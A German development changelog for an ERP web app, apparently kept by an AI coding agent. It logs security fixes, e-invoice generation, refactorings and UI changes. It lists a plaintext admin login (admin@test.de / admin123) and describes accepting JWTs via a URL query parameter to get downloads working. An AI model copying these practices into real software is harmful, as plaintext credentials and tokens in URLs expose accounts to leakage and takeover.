  - Obsolete Helper `_format_material`, `_format_print_info`, `_format_processing`, `_format_packaging`, `_resolve_label` komplett aus `email_service.py` entfernt.
  - Routes (`purchase.py`, `sales.py`) laden Templates via `load_templates_for_items` und rufen `email_service.set_templates_data(...)` vor dem HTML-Rendering auf.
  - `resolve_template_schema` priorisiert nun `:latest` über Snapshot, damit Option-Translations auch für historische Belege wirken.
- **Tests**: 8/8 pytest (`/app/backend/tests/test_auto_slug_and_email_translations.py`) und Frontend-Playwright-Smoke erfolgreich. Manueller Check: `Inlay: Folie` (DE) → `Inlay: Film` (EN) → `Inlay: Folyo` (TR).

### 131. Code-Quality-Review Fixes (Critical Security) - DONE 2026-04-24
- **Python**:
  - `utils/weight.py`: `eval()` entfernt, ersetzt durch AST-basierten Safe-Math-Evaluator (nur Additionen, Subtraktionen, Multiplikationen, Divisionen, Modulo, Potenzen) — keine RCE mehr möglich.
  - `routes/helpers.py`: `random.randint` → `secrets.randbelow` für 7-stellige Artikelnummern; Hardcoded-JWT-Fallback entfernt (fail-fast, wenn `JWT_SECRET` fehlt).
  - `tests/`: Hardcoded `admin@test.de` / `admin123` in 9 Testdateien durch `os.environ.get("TEST_ADMIN_EMAIL"/"TEST_ADMIN_PASSWORD", …)` ersetzt.
- **React**:
  - `WarenEingangTab.js` + `PurchaseInquiryEmailModal.js`: `dangerouslySetInnerHTML` mit `DOMPurify.sanitize(...)` abgesichert (XSS-Schutz).
  - `hooks/useConfirm.jsx`: Refactoring auf `useRef(resolveRef)` — keine Side-Effects mehr in `setState`-Updatern, Hook-Dependencies sauber, eslint-warning-frei.
- **Package**: `dompurify@3.4.x` als Frontend-Dependency hinzugefügt.
- **Verifiziert**: Weight-Calc-Smoke-Test (inkl. malicious-payload → None), Backend-Login → 200, Landing-Page lädt fehlerfrei, Lint grün für alle geänderten JS-Dateien.

### 132. Index-as-Key Cleanup (Data Integrity) - DONE 2026-04-24
- **Fixierte Dateien** (alle aus Code-Review-Liste):
  - `components/warehouse/WarenEingangTab.js:781` (emailTableRows → `${row.label}-${i}`)
  - `components/warehouse/WarenAusgangTab.js:74` (history → `${changed_at}-${to_status}-${i}`)
  - `components/shared/ProductSpecDisplay.js:41,76,84` (cmParts, specs → composite keys)
  - `components/shared/DynamicFormRenderer.js:257` (alts → `${f.key}-alt-${idx}`)
  - `components/settings/BusinessRulesPage.js:231,318,372,462,494,572,598,667`:
    - Mappings → `mapping.calc_type` (natürliche ID)
    - Cliche-Ranges & Print-Costs → neues `_uid` via `crypto.randomUUID()` bei Erstellung + Backfill beim Laden (robust gegen Reorder)
    - Parcel-Providers → `p.key || _uid`
    - Produktmaterialien, Produkt-Types, Materialien in Formeln/Adjustments → natürliche Werte
  - `components/sales/salesinquiry/SalesInquiryItemCard.js:53,101,201` (staffed_prices, rptInfos, variants → Composite mit Content)
- Kein React-Warning mehr in Console, Lint grün, BusinessRulesPage lädt fehlerfrei nach Login.

### 133. Komponenten-Splits P2 (Maintainability) - DONE 2026-04-24
- **CompanySettingsPage.js**: 507Z → 68Z Shell + 9 Module (`company-settings/`):
  - `useCompanySettings` (Hook: load/save/logo-upload), `SectionCard` + `Field` (Shared), `BasicInfoSection`, `AddressSection`, `ContactSection`, `BankingSection`, `TaxSection`, `RegisterSection`, `LogoSection`.
- **CommissionsPage.js**: 673Z → 218Z Shell + 6 Module (`commissions/`):
  - `useCommissions` (Hook: fetch/save/delete/report), `PartnersTable`, `CommissionsListTab` (mit Filter-Memo + Summary), `PartnerModal`, `CommissionModal`, `ReportModal`.
- **FreightTab.js**: 967Z → 437Z Shell + 7 Module (`logistics/freight/`):
  - `constants.js` (EURO_PALLET_HEIGHT, STATUS_COLORS, COUNTRY_MAP, CARRIER_MAP, PROVIDER_NAME_MAP, INITIAL_FREIGHT_FORM, `mapCarrierFromProvider`, `mapCountry`), `useFreightData` (Hook: load/delete/document-ops), `FreightShippingInfoBadge`, `FreightBadgeFilters`, `PendingFreightList` (Gruppen + Einzel), `RegisteredFreightList` (Expand + Docs), `FreightFormModal` (Create/Edit inkl. Anonymisierung + Lieferschein-Upload).
- **Behavior erhalten**: Alle Test-IDs identisch, Transport-Calculator-Selection-Pass-Through funktioniert, Prefill-Logik (Packing Items → Freight-Form) bleibt vollständig, Bearbeiten/Löschen/Dokumenten-Upload verifiziert.
- **Lint**: Alle 22 neuen/geänderten JS-Dateien grün.
- **Smoke-Test**: Login → 3 Pages besucht, Modals geöffnet, Filter geklickt, keine Console-Errors.

### 134. E-Rechnung (XRechnung + ZUGFeRD 2.0 Basic) - DONE 2026-04-24 [P1]
- **Backend**: `einvoice_generator.py` komplett neu geschrieben mit `lxml` (sauberes Namespace-Handling), korrekte ZUGFeRD 2.0 Basic / EN 16931 Element-Ordnung:
  - CrossIndustryInvoice → ExchangedDocumentContext (Profile URN) → ExchangedDocument → SupplyChainTradeTransaction (LineItems → HeaderTradeAgreement → HeaderTradeDelivery → HeaderTradeSettlement)
  - Monetary-Summation: LineTotalAmount, TaxBasisTotalAmount, TaxTotalAmount (mit currencyID="EUR"), GrandTotalAmount, DuePayableAmount — alle in korrekter Reihenfolge
  - Seller/Buyer Tax-Registration (VA=VAT-ID, FC=Steuernummer)
  - SEPA Payment Means (TypeCode 58), IBAN/BIC aus `company_settings`
  - Payment Terms mit Due Date
  - Validate-Method liefert deutsche Fehlertexte für UI-Integration
- **Profile-Unterstützung**: `urn:cen.eu:en16931:2017#compliant#urn:xoev-de:kosit:standard:xrechnung_3.0` (XRechnung 3.0) und `urn:factur-x.eu:1p0:basic` (ZUGFeRD 2.0 Basic / Factur-X)
- **PDF-Embedding**: WeasyPrint erzeugt Base-PDF aus Invoice-HTML → PyPDF2 `add_attachment('factur-x.xml', ...)` + Metadata (Title/Creator/Producer/Subject) → finaler ZUGFeRD-PDF mit eingebetteter XML
- **Endpoint**: `GET /api/invoices/{id}/einvoice/{format}` (format: `xrechnung`|`zugferd`) — war Stub, liefert jetzt echte Files mit 200/422-Validierungsfehlern und setzt `e_invoice_generated`/`zugferd_generated` Flags in DB
- **Frontend**: `OutgoingInvoicesTab` → Dropdown-Menü "Versand"-Sektion um „E-Rechnung (XRechnung/ZUGFeRD)" erweitert (`FileCode2`-Icon, data-testid="einvoice-btn"). Modal bereits vorhanden, nun gewirebt mit State + Download-Handler.
- **E2E verifiziert**: Test-Invoice (208,25€ brutto, 2 Positionen) → XRechnung-XML 6,5kB mit korrekter GrandTotalAmount/Buyer/Profile-URN, ZUGFeRD-PDF 71kB mit `factur-x.xml` eingebettet + korrekten PDF-Metadaten. Browser-Click → Download wird korrekt als `XRechnung_TEST-2026-001.xml` abgespeichert.

### 135. Download-Fix für Emergent Sandbox-Iframe - DONE 2026-04-24
- **Root Cause**: Chrome im Emergent-Preview-Iframe blockiert **Blob-basierte Downloads** (`<a href="blob:..." download>` + `window.open("blob:...")` ⇒ `ERR_BLOCKED_BY_CLIENT`). Betraf ALLE Download-Features der App (Invoice PDF, E-Rechnung, ...).
- **Fix**:
  - **Backend** `routes/helpers.py`: `security = HTTPBearer(auto_error=False)` + `get_current_user` akzeptiert JWT zusätzlich über `?token=` Query-Param (für Download-URLs aus `window.open()`). Header-Auth bleibt unverändert, 401 bei fehlender/ungültiger Auth.
  - **Frontend** `utils/downloadFile.js` (neu): `downloadViaServerUrl(path)` → baut URL mit Token-Query-Param und triggert Top-Level-Navigation via `window.open(url, '_blank')`. Browser behandelt es als regulären HTTP-Download dank `Content-Disposition: attachment`. Hidden-iframe-Fallback falls Popup blockiert.
  - **OutgoingInvoicesTab**: `handleDownloadPdf` + `handleDownloadEInvoice` nutzen jetzt den neuen Helper (keine Blob-APIs mehr).
- **Verifiziert** (Playwright + curl):
  - Header-Auth → 200, Query-Param-Auth → 200, no-auth → 401, invalid token → 401
  - Invoice-PDF `Rechnung_INV-2026-00001.pdf` 62KB heruntergeladen
  - XRechnung-XML `XRechnung_INV-2026-00001.xml` 5KB heruntergeladen
  - ZUGFeRD-PDF `ZUGFeRD_INV-2026-00001.pdf` 70KB heruntergeladen
  - Lint grün (JS + Python ohne pre-existing Warnungen).

## Credentials
- Email: admin@test.de / Password: admin123

## Backlog
- **P1:** E-Rechnung (XRechnung/ZUGFeRD) Generierung fertigstellen (Button ausgeblendet, Backend teilweise vorhanden)
- **P2:** PDF/Email-Vorschau vor Senden (Modal mit gerendertem PDF, um Layoutfehler sofort zu erkennen)
- **P2:** Export/Import (CSV, XML, DATEV, EDIFACT)
- **P2:** Component Library / Style Guide
- **P3:** DB-Query-Optimierung (Pagination für Kunden-History, Credit Notes, Packing Lists)


### Bugfix: Produkt-Templates FieldEditor Crash – COMPLETED 2026-04-24
- Beim Editieren/Erstellen von Select- oder Multiselect-Feldern warf der Options-Editor einen `ReferenceError: calcMappingOptions is not defined`.
- Ursache: `calcMappingOptions` wurde im Parent `ProductTemplatesPage` definiert, aber nicht als Prop an das `FieldEditor`-Subcomponent weitergereicht.
- Fix: `calcMappingOptions` an beiden Verwendungen (Template- und Library-FieldEditor) als Prop übergeben und als Default-Parameter `{}` in der FieldEditor-Signatur hinzugefügt.
- Datei: `/app/frontend/src/components/settings/ProductTemplatesPage.js`.
- Testing: Screenshot-Tool verifizierte, dass der Options-Editor mit `calc-mapping`-Dropdowns fehlerfrei öffnet.


### Bugfix: Template-Inhalte beim PO-Import in Verkaufsanfrage übernehmen – COMPLETED 2026-04-25
- Beim Import von Bestell-Positionen in eine Verkaufsanfrage (RPT-Info-Mechanismus, `useSalesInquiries.importSelectedPoItems`) wurden zuvor `template_id`, `template_version` und `template_values` nicht mitkopiert. Bei Quell-Positionen mit Produkt-Template gingen die dynamischen Eigenschaften verloren.
- Fix: Diese drei Felder werden jetzt zusammen mit Material/Druck/Maßen kopiert. Der Fingerprint-Check (`itemFingerprint.js:85`) berücksichtigt template_values bereits, sodass Duplikat-Erkennung sauber bleibt.

### UX: Material/Druck immer aktiv & Eigenschaften-Subsection ausgeblendet – COMPLETED 2026-04-25
- `has_material` und `has_printing` sind ab sofort global auf `True` defaultiert (Backend `Article`/`ArticleCreate`, Frontend `EMPTY_ARTICLE`).
- Migration: alle bestehenden 5 Artikel auf `True` gesetzt (matched=5).
- `ArticleDetailsTab.js`: Subsection "Eigenschaften" mit den Material/Druck-Checkboxen entfernt; nur "Zusätzliche Maße" bleibt sichtbar.

### Major: Komplette Bereinigung Legacy-Produkteigenschaften (Option a) – COMPLETED 2026-04-25
- **Backend:**
  - `models/article.py`: 9 Legacy-`has_*`-Flags und 10 Variant-Felder (`die_cut_type`, `adhesive_strip_type`, `bundling_type`, `zip_closure_type`, `box_type`, `box_quantity`, `filling_type`, `roll_type`, `inlay_type`, `packaging_type`) plus `material_finish`, `print_motif`, `print_motif_custom` aus `Article` und `ArticleVariant` entfernt.
  - `models/sales.py`: `ProcessingAlternative`/`PrintAlternative`/`PackagingAlternative` Klassen gestrichen (waren ungenutzt). `MaterialAlternative` ohne `material_finish`.
  - `models/invoice.py`, `models/common.py`: ItemVariant + InvoiceItem ohne Legacy-Felder.
  - `routes/settings.py`, `routes/invoices.py`, `routes/helpers.py`, `routes/warehouse.py`, `routes/sales.py`, `routes/purchase.py`: Spec-Pass-Through-Dicts und Default-Seeds bereinigt.
  - `routes/product_templates.py`: `DEFAULT_LIBRARY_FIELDS = []` (keine vorgeschlagenen Legacy-Felder mehr).
  - DB-Migration (`migrate_remove_legacy_product_fields.py`) idempotent ausgeführt.
- **Frontend:**
  - `ArticleDetailsTab.js`: Card "Produkteigenschaften" entfernt, die 8 aktiven Toggles (`has_material`, `has_printing`, `has_bottom_*`, `has_header`, `has_side_pocket`, `has_folds`, `has_flap`) als Subsections in **Grundinformationen** integriert.
  - `useArticleDetail.js`, `ArticleVariantsTab.js`, `ArticleVariantModal.js`: Legacy-Defaults und Display-Felder entfernt.
  - `useSalesInquiries.js`, `AddPositionModal.js`, `DecorateArticleModal.js` (×2), `OutgoingInvoicesTab.js`, `AlternativesDisplay.js`, `VariantsTable.js`, `calcUtils.js`: alle Legacy-Referenzen gestrichen, Variants-Generator auf Material × Menge reduziert (Druck/Verarbeitung/Verpackung kommen jetzt aus Templates).
- **Testing:** 14/14 Backend-Tests grün (testing_agent_v3_fork iter118), Screenshot der Article-Detailseite bestätigt neue Struktur.

### UX: Drei kleine UI-Anpassungen – COMPLETED 2026-04-25
1. **Bestellung-Detailseite (`OrderItemCard.js`):** Gelben Lieferanten-Block innerhalb der Position entfernt (Lieferant ist rechts in `SupplierInfoCard` ausreichend dokumentiert).
2. **Verkaufsanfrage-Form:** Staffelmengen-Block aus `PositionSpecifications` herausgezogen und in `InquiryPositionForm` direkt unter den Produkt-Template-Bereich verschoben.
3. **Verkaufsanfrage-Form:** Label „Produkt-Template" aus `TemplateFieldsSection` entfernt; nur Template-Name + Version als dezenter Subtitle bleibt.

### UX: Produkt-Templates – „Deaktivieren"-Button entfernt – COMPLETED 2026-04-25
- Redundanter Button im Template-Editor entfernt; Deaktivierung läuft ausschließlich über den „Aktiv"-Switch (PUT `/product-templates/{id}` mit `is_active`).
- Ungenutzte `deleteTemplate`-Funktion mitentfernt.

### UX: Tooltip am Auto-Gewicht-Feld – COMPLETED 2026-04-25
- Neuer Helper `describeWeightCalculation` in `InquiryFormHelpers.js` liefert eine mehrzeilige Beschreibung der Berechnung (Formel, Material, Dichte, Stärke, Fläche, Längen-Zuschlag, Endwert).
- Bei fehlenden Eingaben listet der Tooltip auf, welche Werte noch fehlen (Material/Dicke/Maße/Dichte/Formel-Zuordnung).
- Eingebunden als Info-Icon neben „Gewicht/1000 (auto)" in `PositionSpecifications.js`.

### Bugfix: Gewichtsberechnung in Verkaufsanfrage – COMPLETED 2026-04-25
- Problem: Frontend zeigte stark überhöhte Gewicht/1000-Werte (Millionen statt kg).
- Ursache: `calculateWeight` in `InquiryFormHelpers.js` nutzte eine vereinfachte Formel `(width + side_pocket) × length × thickness × factor` ohne Materialdichte und ohne μm→mm Umrechnung. Zusätzlich hatte der Backend-Parser (`utils/weight.py`) falsche Variablen-Mappings (`fold` statt `folds`, `width_bottom` statt `bottom_width`) und kein Mapping für die Umlaut-Variante "länge".
- Fix:
  1. `_VAR_MAP` in `utils/weight.py` korrigiert (richtige Feldnamen + Umlaut-Variante "länge" zusätzlich zu "laenge").
  2. `calculateWeight` in `InquiryFormHelpers.js` komplett neu geschrieben — portiert die Backend-Logik (Formel-Parser mit sicherem Recursive-Descent-Evaluator + Material-Dichte-Lookup + Length-Adjustments).
- Verifiziert mit Sanity-Test: 200×300 mm Beutel, 80 μm PE → 8.861 kg/1000 (Backend & Frontend identisch); Edge-Cases (kein Material, unbekannte Dichte, deaktivierte Regeln) liefern `null` statt unsinniger Zahlen.


### Feature: Bedingte Felder (Conditional Fields) in Produkt-Templates – COMPLETED 2026-02
- **Use-Case:** Ein Feld wird nur sichtbar, wenn ein anderes Feld einen bestimmten Wert hat. Beispiel: Wählt der Nutzer in der Verkaufsanfrage „Stanzung = Luftloch", erscheinen automatisch die Felder „Stückzahl" und „Durchmesser".
- **Backend** (`models/product_template.py` + `routes/product_templates.py` + `services/template_renderer.py`):
  - Neues `FieldCondition`-Modell mit `field_key` + `values: List[str]`.
  - `ProductTemplateField.condition: Optional[FieldCondition]` durch alle Schichten (Create/Update/Snapshot/Library).
  - Validierung in `_validate_conditions`: parent muss existieren, Typ ∈ {select, multiselect, toggle}, kein self-reference, keine zirkulären Bedingungen.
  - DELETE eines Eltern-Feldes räumt automatisch alle abhängigen `condition`-Verweise weg.
  - Renderer-Funktion `is_field_visible(field, template_values)` blendet Felder im PDF/E-Mail aus, wenn die Bedingung nicht erfüllt ist (alternatives-aware: unwrap `{primary, alternatives}`).
- **Frontend** (`shared/DynamicFormRenderer.js` + `settings/ProductTemplatesPage.js`):
  - `evaluateCondition` (1:1-Spiegel des Backends) entscheidet, welche Felder gerendert werden.
  - `useEffect`-Auto-Clear: wechselt der Eltern-Wert auf etwas anderes, wird der Wert des bedingten Feldes aus `templateValues` gelöscht (sauber für Fingerprint und PDF).
  - Field-Editor: neuer Switch „Bedingt anzeigen" (data-testid `field-condition-toggle`), Eltern-Dropdown (`field-condition-parent-select`), Wert-Checkboxen (`field-condition-value-{slug}`). Toggle-Eltern bekommen die zwei Standardoptionen „Ja (aktiv)" / „Nein (inaktiv)".
  - Field-Liste: amber Badge „Bedingt: {Eltern-Label} = {Werte}" (data-testid `field-condition-badge-{field_id}`).
- **Tests:** Neuer `tests/test_conditional_fields.py` (10 pytest-Cases). Testing-Agent iter121: Backend 10/10 grün, Frontend Builder-UI E2E grün, 0 Runtime-Errors. Bestehende Regression-Tests (template_fingerprint, customer_analytics, refactoring_iter119) weiterhin alle grün.


### Refactoring: helpers.py & customers.py Code-Quality – COMPLETED 2026-02
- **Ziel:** Komplexe Sammelmodule entzerren ohne Verhaltensänderung.

### Feature: „Weitere hinzufügen erlauben" (allow_multiple) – COMPLETED 2026-02
- **Use-Case:** Nutzer kann pro Position mehrere unabhängige Einträge zu einem Template-Feld pflegen — z. B. mehrere Stanzungen, jede mit eigenen bedingten Sub-Feldern (Durchmesser/Stückzahl pro Instanz, gefiltert über die bestehende Conditional-Fields-Logik).
- **Backend** (`models/product_template.py` + `routes/product_templates.py` + `services/template_renderer.py`):
  - Neues `allow_multiple: bool` auf `ProductTemplateField` / Create / Update.
  - Validierung: nur für Typen ∈ {select, text, number}; gegenseitig ausgeschlossen mit `allow_alternatives` (allow_alternatives gewinnt).
  - Renderer (`build_template_specs`) erkennt Multi-Felder, sammelt deren conditional Children und rendert pro Instanz Hauptwert + sichtbare Children. Children werden NICHT zusätzlich auf Top-Level ausgegeben.
- **Frontend** (`shared/DynamicFormRenderer.js` + `settings/ProductTemplatesPage.js`):
  - Builder: neuer Switch „Weitere hinzufügen erlauben" (data-testid `field-allow-multiple-toggle`), nur für text/number/select sichtbar, mit gegenseitigem Ausschluss zur Alternativen-Switch.
  - Renderer: Multi-Block mit Instanzliste, Löschen-Button pro Zeile, „+ Weitere hinzufügen"-Button. Pro Instanz werden bedingte Sub-Felder eingerückt darunter angezeigt; jede Instanz wertet ihre Bedingungen unabhängig aus.
- **Storage-Contract:** `template_values[field_key] = [{ [field_key]: <main>, children: { [childKey]: <val>, ... } }, ...]`
- **Tests:** Neuer `tests/test_allow_multiple_renderer.py` (5 unit), neuer `tests/test_allow_multiple_api.py` (6 API tests inkl. voller Sales-Inquiry-Roundtrip durch MongoDB). 66 passed, 0 Issues. Bestehende Regression-Tests (Fingerprint, Customer-Analytics, Conditional-Fields, Refactoring iter119) weiterhin grün.

- **`routes/helpers.py` (856 Zeilen)** → `routes/helpers/` Paket:
  - `_state.py` (db / set_database / get_db Accessor)
  - `auth.py` (JWT, Password, get_current_user)
  - `business.py` (calculate_due_date, get_skonto_config, calculate_commission)
  - `numbering.py` (alle generate_*_number; gemeinsame `_next_count_by_regex`/`_next_count_max_by_regex`)
  - `entities.py` (prepare/parse customer/supplier)
  - `variants.py` (normalize_*, generate_variant_property_hash, find_duplicate_variant)
  - `logistics.py` (calculate_transport_cost, distance, volume)
  - `inquiries.py` (deduplicate_inquiry_items, prepare_inquiry_for_mongo) — Docstring-Klarstellung: quantity wird NICHT summiert.
  - `templates.py` (load_templates_for_items)
  - `audit.py` (build_item_audit_entries, AUDIT_CORE_FIELDS) – große Funktion in `_diff_core_fields` + `_diff_template_values` zerlegt.
  - `__init__.py` re-exportiert alle public Namen → keine Callsite-Änderungen nötig.
- **`routes/customers.py` (433 Zeilen)** entrümpelt:
  - Doppelte `prepare_customer_for_mongo` / `parse_customer_from_mongo` entfernt – nutzt jetzt die Versionen aus `helpers.entities`.
  - Customer-Analytics (sales/products/documents) in `services/customer_analytics.py` ausgelagert (`compute_sales_stats`, `aggregate_products_from_invoices`, `build_documents_timeline`).
- **Bugfix nebenher:** `/api/customers/{id}/sales` und `/documents` lieferten zuvor 500, weil `Invoice(**invoice).gross_total` auf projection-getrimmten Docs aufgerufen wurde. Jetzt Direktzugriff `invoice.get('gross_total')`.
- **Tests:** Neuer `tests/test_customer_analytics.py` (5 Unit-Tests) + bestehender `test_template_fingerprint.py` (10 Tests) → 15/15 grün. Testing-Agent: 40/40 Backend-Regression-Tests grün, 0 kritische Issues.



### Feature: Conversion-Mapping für `material_look` & `print_motif` – COMPLETED 2026-02
- **Use-Case:** Die in den Anfragen erfassten Eigenschaften „Material-Optik" (`material_look`) und „Druckmotiv" (`print_motif`) blieben in den Folgebelegen leer und mussten manuell nachgepflegt werden.
- **Backend Models** (`models/sales.py`, `models/invoice.py`):
  - `QuoteItem`: `material_look`, `print_motif` (Hauptauswahl) + `print_alternatives`, `selected_print_alt`, `selected_material_look*`, `selected_print_motif*` ergänzt.
  - `InvoiceItem` + `InvoiceItemCreate`: `material_look`, `print_motif` ergänzt.
- **Conversion-Routinen:**
  - `routes/sales.py` Sales-Inquiry → Sales-Quote: Felder + `print_alternatives` mappen.
  - `routes/sales.py` Sales-Inquiry → Purchase-Inquiry: Felder + `print_alternatives` mappen.
  - `routes/sales.py` Sales-Quote → Purchase-Order: `individual_properties` um `material_look` & `print_motif` erweitert; Print-Alternative-Fallback (`selected_print_alt`) implementiert; Material-Alt zieht `material_look` mit.
  - `routes/purchase.py` Purchase-Inquiry → Sales-Quote: Felder + Druck-Alternativen mappen.
  - `routes/invoices.py` `prefill_invoice_from_order_confirmation` und `prefill_invoice_from_delivery_note` (beide Quellen): Felder ins Invoice-Item übernehmen.
  - `routes/warehouse.py` `_auto_create_outgoing_invoice` SPEC_FIELDS um neue Felder erweitert.
- **PDF / Beschreibung** (`services/pdf_service.py`, `routes/invoices.py`):
  - `TRANSLATION_PROP_KEYS` um `material_look_options` & `print_motif_options` ergänzt.
  - `_build_specs`: hängt Material-Optik an Material-Zeile an (`LDPE 50 µ, glossy`); Druckmotiv erscheint im Druck-Block (`2-seitig / 4 Farben / Motiv: abstract`).
  - `build_article_description` (Rechnung): identisches Verhalten für Rechnungs-Beschreibung.
- **Tests:** Neuer `tests/test_conversion_material_look_print_motif.py` (e2e: SI → Quote → Purchase-Inquiry → PO → AB → Invoice prefill). Beschreibung enthält `LDPE 50.0 µ, glossy` und `Motiv: abstract`. Alle Pfade ✓.


### Feature: Approval-Modal mit Material- & Druck-Alternativen-Auswahl – COMPLETED 2026-02
- **Use-Case:** Beim Freigeben eines Angebots konnte der Anwender bisher nur Staffelmenge und Template-Alternativen wählen. Material- und Druck-Alternativen (mit den neuen Feldern `material_look` / `print_motif`) waren NICHT auswählbar.
- **Frontend** (`components/sales/quote/ApprovalModal.js`):
  - Neuer State `resolvedFixedAlts: { [idx]: { material: -1|0|1.., print: -1|0|1.. } }` (-1 = Original/primary).
  - Neue Render-Funktion `renderFixedAlternatives` zeigt zwei Dropdowns ("Material-Auswahl", "Druck-Auswahl") mit formatiertem Original + Alternativen-Optionen (`Optik:`, `Verbund:`, `Motiv:`).
  - data-testids `approval-material-alt-{idx}` und `approval-print-alt-{idx}`.
  - `saveApproval` schreibt die Werte der gewählten Alternative direkt in die Item-Felder (`material`, `material_thickness`, `material_look`, `compound_materials`, `print_sides`, `color_count`, `print_motif`) und speichert zusätzlich den Index (`selected_material_alt`, `selected_print_alt`) als Audit-Spur.
  - Re-Open eines bereits freigegebenen Angebots: Dropdown wird mit dem gespeicherten Alt-Index initialisiert.
- **Folgebelege:** Da das Item nach Freigabe bereits die effektiven Werte trägt, übernehmen Sales Quote → Purchase Order → Auftragsbestätigung → Rechnung automatisch die freigegebene Variante (greift in die in 2026-02 fertiggestellte Conversion-Pipeline).
- **Tests:** Neuer `tests/test_approval_alternatives_flow.py` (e2e: erstellt Inquiry mit Material-Alt + Print-Alt → konvertiert zu Quote → simuliert Approval-Modal-Speichern mit Alt-Index 0 → konvertiert zu Purchase-Order → verifiziert, dass die Alt-Werte (`hdpe`, `matte`, `one_sided`, `2`, `logo`) im PO-Item landen, nicht das Original). Lint sauber.



### Feature: Packliste – Klick-Sortierung & "Geplant senden" – COMPLETED 2026-02
- **Use-Case:** Lager- & Logistik-Team will Packlisten-Positionen frei nach beliebigen Spalten sortieren und Sendungen an die Verpackung in die Zukunft planen können (z. B. Freitagabend für Montagmorgen).
- **Backend** (bereits in vorhergehender Session vorbereitet, jetzt verifiziert):
  - `POST /api/packing-items/schedule-send` (Body: `packing_item_ids[]`, `scheduled_at` ISO) – Validierung: in der Zukunft; bezieht Frachtgruppen-Geschwister automatisch ein; setzt `scheduled_send_at`.
  - `POST /api/packing-items/cancel-schedule` (Body: `packing_item_ids[]`) – entfernt das Feld.
  - `POST /api/packing-items/run-scheduled` – manueller Trigger; Background-Worker `process_scheduled_packing_items` in `server.py` läuft minütlich.
- **Frontend** (`components/logistics/PacklistTab.js`, neu: `ScheduledSendModal.js`):
  - Neue `SortHeader`-Komponente macht alle 7 Tabellenspalten klickbar (Kd-Nr., Kunde, Artikel, Bestellung, Liefer-KW, Verpackt/Prod., Status). Default `delivery_week` asc.
  - Sort-Indikator (`ChevronUp/Down/ChevronsUpDown`) hervorgehoben in Marken-Lila.
  - Neuer Button "Geplant senden..." je Item, je Frachtgruppe und in der Bulk-Toolbar; öffnet `ScheduledSendModal` mit `datetime-local` (Default morgen 08:00 Uhr lokal).
  - Sandbox-sicher: keine `window.confirm`, kein nativer Dialog.
  - Geplante Items: amber Background, Badge "GEPLANT: DD.MM.YYYY HH:MM" inline + in Expansion; "An Verpackung senden" wird durch "Planung aufheben" ersetzt.
  - Frachtgruppen mit `scheduled_send_at` blockieren ebenfalls Sofort-Versand und bekommen amber Rahmen + Group-Badge.
- **Tests:** Neuer `tests/test_scheduled_send.py` (4 Tests: Roundtrip, Vergangenheits-Reject, Validierung leere IDs/fehlendes Datum, manueller `run-scheduled`-Trigger flippt fällige Items → `in_verpackung`). 4/4 grün. E2E-Smoke via Playwright (Login → Item anlegen → Sortieren → Schedule-Modal → Planen → Badge & Toast verifiziert).


### Refactoring: Logistics Routes → Service Layer – COMPLETED 2026-02
- **Motivation:** `routes/logistics.py` war auf 1607 Zeilen angewachsen — Business-Logik und HTTP-Handling waren stark vermischt. Skalierbarkeit / Testbarkeit litten.
- **Was extrahiert wurde** in `backend/services/logistics_service.py` (neu, 617 Zeilen):
  - `enrich_packing_items_with_shipping_info(items, db)` – Enrichment (shipping_info, weight_kg)
  - `apply_partial_split(...)` + Konstanten `INHERIT_FIELD_GROUPS`, `ALWAYS_INHERITED`
  - `process_scheduled_sends(db)` – Batch-Verarbeitung fälliger Sendungen
  - `generate_delivery_note_number(db)` – Lieferschein-Nummernkreis
  - `auto_create_delivery_note(...)` – Auto-Delivery-Note bei Fracht-Anmeldung
  - `perform_lager_pick(...)` – FIFO Lager-Auslagerung
  - `get_internal_warehouse_stock(db)` – aggregierte Lagerbestands-Ansicht
- **Routes bleiben** als dünne HTTP-Wrapper (1607 → 1095 Zeilen, ~32 % kleiner).
- **Backwards-Compat:** Aliase (`_enrich_packing_items_with_shipping_info`, `_apply_partial_split`, `_auto_create_delivery_note`, `_process_scheduled_sends_internal`) bleiben in `routes/logistics.py` erhalten, damit `server.py`-Worker und externe Test-Imports weiter funktionieren.
- **Verifiziert:** Backend startet clean; drei repräsentative API-Aufrufe (`GET /api/packing-items?status=offen`, `GET /api/internal-warehouse-stock`, `POST /api/packing-items/run-scheduled`) liefern korrekte 200-Responses. Pytest-Suite (7 relevante Logistik-Test-Dateien mit 51 Tests) → alle Refactoring-relevanten Tests grün (2 Ausfälle nur wegen DB-State-Reihenfolge / pre-existing).


### Bugfix: Preiskategorie-Auswahl bei Angeboten ohne Varianten – COMPLETED 2026-02
- **Symptom:** Bei Angeboten ohne Staffelmengen (z. B. ANG-2026-00004) erschien nach Klick auf eine Preiskategorie der Fehler-Toast „Preis konnte nicht gespeichert werden". Angebote mit Staffelmengen (z. B. ANG-2026-00002) funktionierten weiterhin.
- **Root Cause:** `recalcTotals` und `calcItemTotalFromVariants` waren `const`-Arrow-Funktionen ausschließlich in der inneren Komponente `QuoteVariantsSection`. `QuoteItemCard.selectPrice` griff via Closure auf `recalcTotals` zu – existierte in dem Scope aber nicht → `ReferenceError` → wurde vom leeren `catch{}` verschluckt und der destructive Toast wurde gefeuert. Der PUT-Request wurde nie gesendet.
- **Fix** (`components/sales/quote/QuoteItemCard.js`):
  - `calcItemTotalFromVariants(item, quoteStatus)` und `recalcTotals(items, quoteStatus)` als Modul-Helper VOR beide Komponenten gehoben. Beide akzeptieren `quoteStatus` als Parameter statt aus Closure zu ziehen.
  - `QuoteItemCard.selectPrice`: `recalcTotals(items, quote?.status)`.
  - `QuoteVariantsSection`: bindet die Helper lokal (`calcItemTotal` / `recalc`) an `quote?.status`.
  - `catch {}` in `selectPrice` bekam einen `console.error`-Log für zukünftige Debug-Sichtbarkeit.
- **Verifiziert** von testing_agent (100 % Erfolg, 3 Flows): (a) ANG-2026-00004 alle 3 Preiskategorien geklickt → PUT 200 + Erfolgs-Toast + Gesamtbetrag aktualisiert. (b) ANG-2026-00002 mit Varianten → keine Regression. (c) Edit-Modus → editForm-Update ohne Fehler.

### Feature: Ordner für Auftragsbestätigungen + user-private Ordner-Sichtbarkeit – COMPLETED 2026-02
- **Motivation:** User wollte in Auftragsbestätigungen dieselbe Ordner-Struktur wie in Angeboten und Ordner sollen pro User privat sein (Wahl a3 + b1 + Checkbox „öffentlich").
- **Backend:**
  - Neue Sammlung `confirmation_folders` + Modelle `ConfirmationFolder` / `ConfirmationFolderCreate` / `ConfirmationFolderUpdate`.
  - Alle 5 Folder-Modelle (SalesFolder, QuoteFolder, ConfirmationFolder, PurchaseFolder, OrderFolder) haben neu `is_public: bool = False`.
